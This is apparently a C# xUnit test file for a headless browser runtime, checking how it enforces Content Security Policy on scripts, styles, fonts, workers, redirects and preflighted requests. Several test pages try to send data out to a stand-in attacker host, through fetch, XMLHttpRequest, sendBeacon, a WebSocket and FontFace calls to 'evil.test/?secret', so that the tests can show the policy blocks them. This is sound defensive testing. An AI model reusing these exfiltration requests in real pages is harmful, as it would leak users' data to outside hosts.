using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Security.Cryptography;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using RecursiveAI.OneWebRuntime.Host;
using Xunit;

namespace RecursiveAI.OneWebRuntime.Headless.Tests;

/// <summary>What a Content Security Policy lets a document load and run.</summary>
public sealed class ContentSecurityPolicyTests
{
    private const string App = "https://app.test/";

    private sealed class Server : IResourceResolver
    {
        private readonly Dictionary<string, (string Body, string Type, int Status, (string, string)[] Headers)> _routes = [];

        public List<string> Requests { get; } = [];

        public List<string> Sent { get; } = [];

        public Server On(string url, string body = "", string type = "text/javascript", int status = 200, params (string, string)[] headers)
        {
            _routes[url] = (body, type, status, headers);
            return this;
        }

        private readonly Dictionary<string, string> _redirects = [];

        // Keyed by method and URL: the preflight is answered by the route, the request after it redirected.
        public Server Redirect(string request, string location)
        {
            _redirects[request] = location;
            return this;
        }

        public ValueTask<ResourceResponse> FetchAsync(ResourceRequest request, CancellationToken cancellationToken)
        {
            lock (Requests)
            {
                Requests.Add(request.Url.AbsoluteUri);
                Sent.Add(request.Method + " " + request.Url.AbsoluteUri);
            }

            var reply = _routes.GetValueOrDefault(request.Url.AbsoluteUri, ("", "text/javascript", 200, []));
            List<KeyValuePair<string, string>> headers = [new("Content-Type", reply.Type), new("Access-Control-Allow-Origin", "*"), .. reply.Headers.Select(h => new KeyValuePair<string, string>(h.Item1, h.Item2))];
            if (_redirects.TryGetValue(request.Method + " " + request.Url.AbsoluteUri, out string? location))
            {
                return new(new ResourceResponse(307, new MemoryStream()) { Headers = [.. headers, new("Location", location)] });
            }

            return new(new ResourceResponse(reply.Status, new MemoryStream(System.Text.Encoding.UTF8.GetBytes(reply.Body))) { Headers = headers });
        }

        public ValueTask<IWebSocketChannel> ConnectWebSocketAsync(Uri url, IReadOnlyList<string> protocols, string? initiatorOrigin, CancellationToken cancellationToken)
        {
            lock (Requests)
            {
                Requests.Add(url.AbsoluteUri);
            }

            throw new ResourceResolverException("no sockets");
        }
    }

    private static HeadlessPage Load(Server server, string html, string? policy = null, string name = "Content-Security-Policy")
    {
        server.On(App, html, "text/html", headers: policy is null ? [] : [(name, policy)]);
        HeadlessPage page = HeadlessPage.Load(new Uri(App), new HeadlessOptions { Resolver = server });
        page.RunUntilIdle();
        return page;
    }

    private static string Log(HeadlessPage page) => string.Join("|", page.Console.Select(m => m.Text).Where(t => !t.Contains("Content Security Policy", StringComparison.Ordinal)));

    private static string Hash(string text) => "'sha256-" + Convert.ToBase64String(SHA256.HashData(System.Text.Encoding.UTF8.GetBytes(text))) + "'";

    [Fact]
    public void Inline_code_needs_a_nonce_a_hash_or_unsafe_inline()
    {
        const string hashed = "console.log('hashed')";
        string html = "<script nonce=abc>console.log('nonce')</script><script>" + hashed + "</script><script>console.log('bad')</script>" +
            "<script nonce=abc x='<script'>console.log('dangling')</script><button id=b onclick=\"console.log('handler')\">b</button>" +
            "<a id=a href=\"javascript:console.log('url')\">a</a><script nonce=abc>b.click(); a.click()</script>";
        using HeadlessPage strict = Load(new Server(), html, "script-src 'unsafe-inline' 'nonce-abc' " + Hash(hashed));
        Assert.Equal("nonce|hashed", Log(strict));
        using HeadlessPage open = Load(new Server(), html, "default-src 'unsafe-inline'");
        Assert.Equal("nonce|hashed|bad|dangling|handler|url", Log(open));
    }

    [Fact]
    public void Each_kind_of_load_falls_under_its_directive()
    {
        const string html = "<script src=https://cdn.test/s.js></script><script src=https://evil.test/s.js></script>" +
            "<link rel=stylesheet href=https://cdn.test/s.css><link rel=stylesheet href=/own.css><img src=https://img.test/i.png><img src=/own.png>" +
            "<script nonce=n>fetch('https://api.test/v1/x').then(() => console.log('api')); fetch('https://api.test/v2/x').catch(() => console.log('v2 refused'));" +
            "fetch('data:,x').catch(() => console.log('data refused')); new WebSocket('wss://evil.test/w').onerror = () => console.log('socket refused');" +
            "const s = document.createElement('script'); s.src = 'data:text/javascript,console.log(1)'; s.onerror = () => console.log('data script refused'); document.body.append(s)</script>";
        var server = new Server();
        using HeadlessPage page = Load(server, html,
            "default-src 'none'; script-src 'nonce-n' cdn.test; style-src 'self'; img-src *.test; connect-src https://api.test/v1/");
        Assert.Equal(
            [App, "https://api.test/v1/x", App + "own.css", App + "own.png", "https://cdn.test/s.js", "https://img.test/i.png"],
            server.Requests.Distinct().Order(StringComparer.Ordinal).OrderBy(u => u != App));
        foreach (string line in new[] { "api", "v2 refused", "data refused", "socket refused", "data script refused" })
        {
            Assert.Contains(line, Log(page));
        }
    }

    [Fact]
    public void A_redirect_is_checked_again_without_its_path()
    {
        var server = new Server()
            .On("https://cdn.test/lib/hop.js", status: 302, headers: [("Location", "https://cdn.test/elsewhere.js")])
            .On("https://cdn.test/lib/out.js", status: 302, headers: [("Location", "https://evil.test/x.js")]);
        using HeadlessPage page = Load(server, "<script src=https://cdn.test/lib/hop.js></script><script src=https://cdn.test/lib/out.js></script>", "script-src https://cdn.test/lib/");
        Assert.Contains("https://cdn.test/elsewhere.js", server.Requests);
        Assert.DoesNotContain("https://evil.test/x.js", server.Requests);
    }

    [Fact]
    public void Strict_dynamic_trusts_what_a_nonced_script_adds_and_not_what_the_parser_finds()
    {
        var server = new Server()
            .On("https://cdn.test/added.js", "console.log('added')")
            .On("https://app.test/parsed.js", "console.log('parsed')")
            .On("https://app.test/m.js", "import './dep.js'; console.log('module')")
            .On("https://app.test/dep.js", "console.log('dep')");
        using HeadlessPage page = Load(server,
            "<script src=/parsed.js></script><script type=module src=/m.js nonce=n></script>" +
            "<script nonce=n>const s = document.createElement('script'); s.src = 'https://cdn.test/added.js'; document.documentElement.append(s)</script>",
            "script-src 'nonce-n' 'strict-dynamic' 'self' 'unsafe-inline'");
        Assert.Equal(["added", "dep", "module"], Log(page).Split('|').Order(StringComparer.Ordinal));
    }

    [Fact]
    public void A_nonce_passes_to_the_imports_of_its_module()
    {
        var server = new Server().On("https://app.test/m.js", "import './dep.js'; console.log('module')").On("https://app.test/dep.js", "console.log('dep')");
        using HeadlessPage page = Load(server, "<script type=module src=/m.js nonce=n></script>", "script-src 'nonce-n'");
        Assert.Equal("dep|module", Log(page));
    }

    [Fact]
    public void Without_unsafe_eval_the_page_compiles_no_strings_and_the_host_still_does()
    {
        using HeadlessPage page = Load(new Server(),
            "<script nonce=n>for (const f of [() => eval('1'), () => new Function('return 1')]) try { f(); console.log('compiled') } catch (e) { console.log(e.name) }" +
            "setTimeout(\"console.log('timer')\", 0); function pageEval() { return eval('2') }</script>",
            "script-src 'nonce-n'");
        Assert.Equal("EvalError|EvalError", Log(page));
        var isolated = page.Script.GetOrCreateIsolatedWorld("host");
        Assert.Equal(3, page.RunOnLoop(() => isolated.Evaluate("eval('new Function(\"return 3\")()')").AsNumber));
        Assert.Equal(2, page.RunOnLoop(() => page.Script.MainWorld.Evaluate("pageEval()").AsNumber));
    }

    [Fact]
    public void A_meta_policy_applies_from_where_it_is_and_report_only_blocks_nothing()
    {
        using HeadlessPage meta = Load(new Server(), "<head><script>console.log('before')</script><meta http-equiv=Content-Security-Policy content=\"script-src 'none'\">" +
            "<script>console.log('after')</script></head>");
        Assert.Equal("before", Log(meta));
        using HeadlessPage report = Load(new Server(), "<script>console.log('ran')</script>", "script-src 'none'", "Content-Security-Policy-Report-Only");
        Assert.Equal("ran", Log(report));
        Assert.Contains(report.Console, m => m.Text.StartsWith("Report only: ", StringComparison.Ordinal));
    }

    [Fact]
    public void Documents_without_a_response_of_their_own_keep_the_policy()
    {
        using HeadlessPage page = Load(new Server(),
            "<script nonce=n>window.addEventListener('message', e => console.log(e.data))</script>" +
            "<iframe id=blank></iframe><iframe srcdoc=\"<script>parent.postMessage('srcdoc bad','*')</script><script nonce=n>parent.postMessage('srcdoc','*')</script>\"></iframe>" +
            "<iframe sandbox=allow-scripts srcdoc=\"<script>parent.postMessage('sandboxed bad','*')</script><script nonce=n>parent.postMessage('sandboxed','*')</script>\"></iframe>" +
            "<script nonce=n>const d = blank.contentDocument, s = d.createElement('script'); s.textContent = \"console.log('blank bad')\"; d.body.append(s)</script>",
            "script-src 'nonce-n'");
        Assert.Equal(["sandboxed", "srcdoc"], Log(page).Split('|').Order(StringComparer.Ordinal));
    }

    [Fact]
    public void A_refused_request_is_not_preflighted()
    {
        const string html = "<script nonce=n>const u = 'https://evil.test/?secret', h = { headers: { 'x-a': '1' } };" +
            "const no = name => () => console.log(name);" +
            "fetch(u, { method: 'PUT' }).catch(no('method'));" +
            "fetch(u, h).catch(no('header'));" +
            "fetch(u, { method: 'OPTIONS', redirect: 'manual' }).catch(no('options'));" +
            "for (const [name, async, upload] of [['xhr', true, false], ['upload', true, true], ['sync', false, false]]) {" +
            "const x = new XMLHttpRequest(); if (upload) x.upload.onprogress = () => {}; if (async) x.onerror = no(name); x.open(upload ? 'POST' : 'PUT', u, async);" +
            "try { x.send('b'); } catch { console.log(name); } }" +
            "navigator.sendBeacon(u, new Blob(['{}'], { type: 'application/json' }))</script>";
        var server = new Server();
        using HeadlessPage page = Load(server, html, "script-src 'nonce-n'; connect-src 'self'");
        Assert.Equal(["GET " + App], server.Sent);
        Assert.Equal(["header", "method", "options", "sync", "upload", "xhr"], Log(page).Split('|').Order(StringComparer.Ordinal));
    }

    [Theory]
    [InlineData("script-src 'nonce-n'; font-src 'self'", 1)]
    [InlineData("script-src 'nonce-n'", 2)]
    public void A_font_that_script_loads_is_held_to_font_src(string policy, int requests)
    {
        var server = new Server();
        using HeadlessPage page = Load(server, "<script nonce=n>new FontFace('X', 'url(https://evil.test/?secret)').load().catch(() => console.log('no'))</script>", policy);
        Assert.Equal(requests, server.Sent.Count);
        Assert.Equal("no", Log(page));
    }

    [Fact]
    public void A_preflighted_request_is_checked_again_at_each_redirect()
    {
        (string, string)[] allow = [("Access-Control-Allow-Methods", "PUT")];
        var server = new Server()
            .On("https://api.test/v1/out", status: 204, headers: allow)
            .On("https://api.test/v1/in", status: 204, headers: allow)
            .On("https://api.test/v2", status: 204, headers: allow);
        server.Redirect("PUT https://api.test/v1/out", "https://evil.test/?secret").Redirect("PUT https://api.test/v1/in", "https://api.test/v2");
        using HeadlessPage page = Load(server,
            "<script nonce=n>for (const name of ['out', 'in']) fetch('https://api.test/v1/' + name, { method: 'PUT' })" +
            ".then(() => console.log(name + ' sent'), () => console.log(name + ' refused'))</script>",
            "script-src 'nonce-n'; connect-src https://api.test/v1/");
        Assert.DoesNotContain(server.Sent, r => r.Contains("evil.test", StringComparison.Ordinal));
        // The path of a source does not count after a redirect, for the preflight as for the request.
        Assert.Contains("OPTIONS https://api.test/v2", server.Sent);
        Assert.Contains("PUT https://api.test/v2", server.Sent);
        Assert.Equal(["in sent", "out refused"], Log(page).Split('|').Order(StringComparer.Ordinal));
    }

    [Fact]
    public void A_worker_does_not_preflight_what_its_policy_refuses()
    {
        var server = new Server()
            .On("https://app.test/w.js", "fetch('https://api.test/x', { method: 'PUT' }).then(() => postMessage('sent'), () => postMessage('refused'))",
                headers: [("Content-Security-Policy", "connect-src 'none'")]);
        using HeadlessPage page = Load(server, "<script>new Worker('/w.js').onmessage = e => console.log(e.data)</script>");
        page.RunUntil(() => Log(page).Length > 0);
        Assert.Equal("refused", Log(page));
        Assert.DoesNotContain(server.Sent, r => r.Contains("api.test", StringComparison.Ordinal));
    }

    [Theory]
    [InlineData("PUT")]
    [InlineData("GET")]
    public void A_report_only_violation_is_reported_once_per_request_and_the_request_sent(string method)
    {
        var server = new Server().On("https://api.test/x", status: 204, headers: [("Access-Control-Allow-Methods", "PUT")]);
        using HeadlessPage page = Load(server,
            "<script>let n = 0; document.addEventListener('securitypolicyviolation', () => n++);" +
            "fetch('https://api.test/x', { method: '" + method + "' }).then(() => setTimeout(() => console.log('sent ' + n)))</script>",
            "connect-src 'none'", "Content-Security-Policy-Report-Only");
        page.RunUntil(() => Log(page).Length > 0);
        Assert.Equal("sent 1", Log(page));
        Assert.Equal(method == "PUT" ? 2 : 1, server.Sent.Count(r => r.Contains("api.test", StringComparison.Ordinal)));
    }

    [Fact]
    public void Workers_are_held_to_worker_src_and_to_their_own_policy()
    {
        var server = new Server()
            .On("https://app.test/w.js", "fetch('https://api.test/x').then(() => postMessage('fetched'), () => postMessage('refused'))",
                headers: [("Content-Security-Policy", "connect-src 'none'")]);
        using HeadlessPage page = Load(server,
            "<script>new Worker('/w.js').onmessage = e => console.log(e.data);" +
            "const b = new Worker(URL.createObjectURL(new Blob(['postMessage(1)']))); b.onerror = () => console.log('blob refused')</script>",
            "worker-src 'self'");
        page.RunUntil(() => Log(page).Split('|').Length == 2);
        Assert.Equal(["blob refused", "refused"], Log(page).Split('|').Order(StringComparer.Ordinal));
    }

    [Fact]
    public void Strict_dynamic_passes_trust_to_elements_and_workers_a_script_makes()
    {
        const string html = "<script>console.log('parser')</script><script nonce=n>const s = document.createElement('script'); " +
            "s.textContent = \"console.log('made')\"; document.head.append(s); " +
            "try { new Worker('/w.js'); console.log('worker') } catch (e) { console.log(e.name) }</script>";
        using HeadlessPage page = Load(new Server(), html, "script-src 'nonce-n' 'strict-dynamic'");
        Assert.Equal("made|worker", Log(page));
    }

    [Fact]
    public void A_sheet_allowed_by_its_nonce_is_painted()
    {
        var server = new Server().On(App + "s.css", "p { width: 7px; display: block }", "text/css");
        using HeadlessPage page = Load(server, "<link rel=stylesheet href=s.css nonce=n><p id=p>p</p><script nonce=n>console.log(p.offsetWidth)</script>",
            "default-src 'nonce-n'");
        Assert.Equal("7", Log(page));
    }

    [Fact]
    public void A_refused_script_fires_error_in_its_place_among_ordered_scripts()
    {
        using HeadlessPage page = Load(new Server().On(App + "a.js", "console.log('a runs')").On(App + "c.js", "console.log('c runs')"),
            "<script nonce=n>for (const [name, src] of [['a', '/a.js'], ['b', 'https://other.test/b.js'], ['m', 'http://app.test/m.js'], ['c', '/c.js']]) {"
            + "const s = document.createElement('script'); s.async = false; s.src = src; s.onload = () => console.log(name + ' load'); "
            + "s.onerror = () => console.log(name + ' error'); document.head.append(s); }</script>",
            "script-src 'self' 'nonce-n' http://app.test");
        Assert.Equal("a runs|a load|b error|m error|c runs|c load", Log(page));
    }

    [Theory]
    [InlineData("<style>#a { width: 50px }</style><div id=a></div>")]
    [InlineData("<div id=a></div><script>const s = document.createElement('style'); s.textContent = '#a { width: 50px }'; document.body.appendChild(s);</script>")]
    [InlineData("<div id=a></div><style></style><script>document.querySelector('style').textContent = '#a { width: 50px }';</script>")]
    [InlineData("<div id=a></div><svg><style>#a { width: 50px }</style></svg>")]
    [InlineData("<div id=a></div><svg id=g></svg><script>const s = document.createElementNS('http://www.w3.org/2000/svg', 'style'); s.textContent = '#a { width: 50px }'; g.appendChild(s);</script>")]
    public void A_refused_style_element_has_no_effect_on_computed_style_or_layout(string markup)
    {
        Assert.Equal("false false", WidthsHold(markup, "style-src 'self'"));
        Assert.Equal("true true", WidthsHold(markup, null));
    }

    [Theory]
    [InlineData("<svg><style nonce=n>")]
    [InlineData("<svg><style>")]
    public void An_svg_style_element_is_allowed_by_nonce_or_hash(string start)
    {
        string policy = start.Contains("nonce", StringComparison.Ordinal) ? "style-src 'nonce-n'" : "style-src 'sha256-a3Zzf/Qu1UJIErvG0Y/Y11AanFwjaiA4Ybvk6mZiLNc='";
        Assert.Equal("true true", WidthsHold("<div id=a></div>" + start + "#a { width: 50px }</style></svg>", policy));
    }

    [Theory]
    [InlineData("<script type=module src=https://other.test/m.js></script>")]
    [InlineData("<link rel=modulepreload href=https://other.test/m.js>")]
    [InlineData("<script nonce=n>const s = document.createElement('script'); s.type = 'module'; s.src = 'https://other.test/m.js'; document.body.appendChild(s);</script>")]
    public void An_element_without_a_nonce_borrows_none_from_an_inline_script(string markup)
    {
        var server = new Server().On("https://other.test/m.js", "console.log('ran')");
        using HeadlessPage page = Load(server, "<!doctype html><body><script nonce=n>1</script>" + markup, "script-src 'nonce-n'");
        page.RunUntilIdle();
        Assert.DoesNotContain("https://other.test/m.js", server.Requests);
        Assert.DoesNotContain("ran", Log(page));
    }

    [Theory]
    [InlineData("<style>body { width: 9px; height: 9px; background-image: url(/r) }</style>", null)]
    [InlineData("<style>@import '/r';</style><p>x</p>", null)]
    [InlineData("<style>@font-face { font-family: f; src: url(/r.woff2) } p { font-family: f }</style><p>x</p>", null)]
    [InlineData("<style>@font-face { font-family: f; src: url(https://other.test/f.woff2) } p { font-family: f }</style><p>x</p>", "https://other.test/f.woff2")]
    public void What_the_renderer_reads_is_checked_at_every_redirect(string markup, string? allowed)
    {
        var server = new Server()
            .On("https://app.test/r", status: 302, headers: ("Location", "https://other.test/x"))
            .On("https://app.test/r.woff2", status: 302, headers: ("Location", "https://other.test/x"));
        using HeadlessPage page = Load(server, "<!doctype html>" + markup, "default-src 'self' " + allowed + "; style-src 'self' 'unsafe-inline'");
        page.RunUntilIdle();
        page.Capture();
        Assert.DoesNotContain("https://other.test/x", server.Requests);
        if (allowed is not null)
        {
            Assert.Contains(allowed, server.Requests);
        }
    }

    [Fact]
    public void A_meta_policy_of_an_xml_document_applies()
    {
        var server = new Server().On("https://app.test/x", "<html xmlns='http://www.w3.org/1999/xhtml'><head><meta http-equiv='Content-Security-Policy' content=\"script-src 'none'\"/></head>" +
            "<body><script>console.log('ran')</script></body></html>", "application/xhtml+xml");
        using HeadlessPage page = HeadlessPage.Load(new Uri("https://app.test/x"), new HeadlessOptions { Resolver = server });
        page.RunUntilIdle();
        Assert.DoesNotContain("ran", Log(page));
    }

    private static string WidthsHold(string markup, string? policy)
    {
        using HeadlessPage page = Load(new Server(), "<!doctype html>" + markup, policy);
        page.RunUntilIdle();
        return page.RunOnLoop(() => page.Script.Engine.ToDisplayString(page.Script.Engine.Evaluate("(getComputedStyle(a).width === '50px') + ' ' + (a.offsetWidth === 50)")));
    }
}
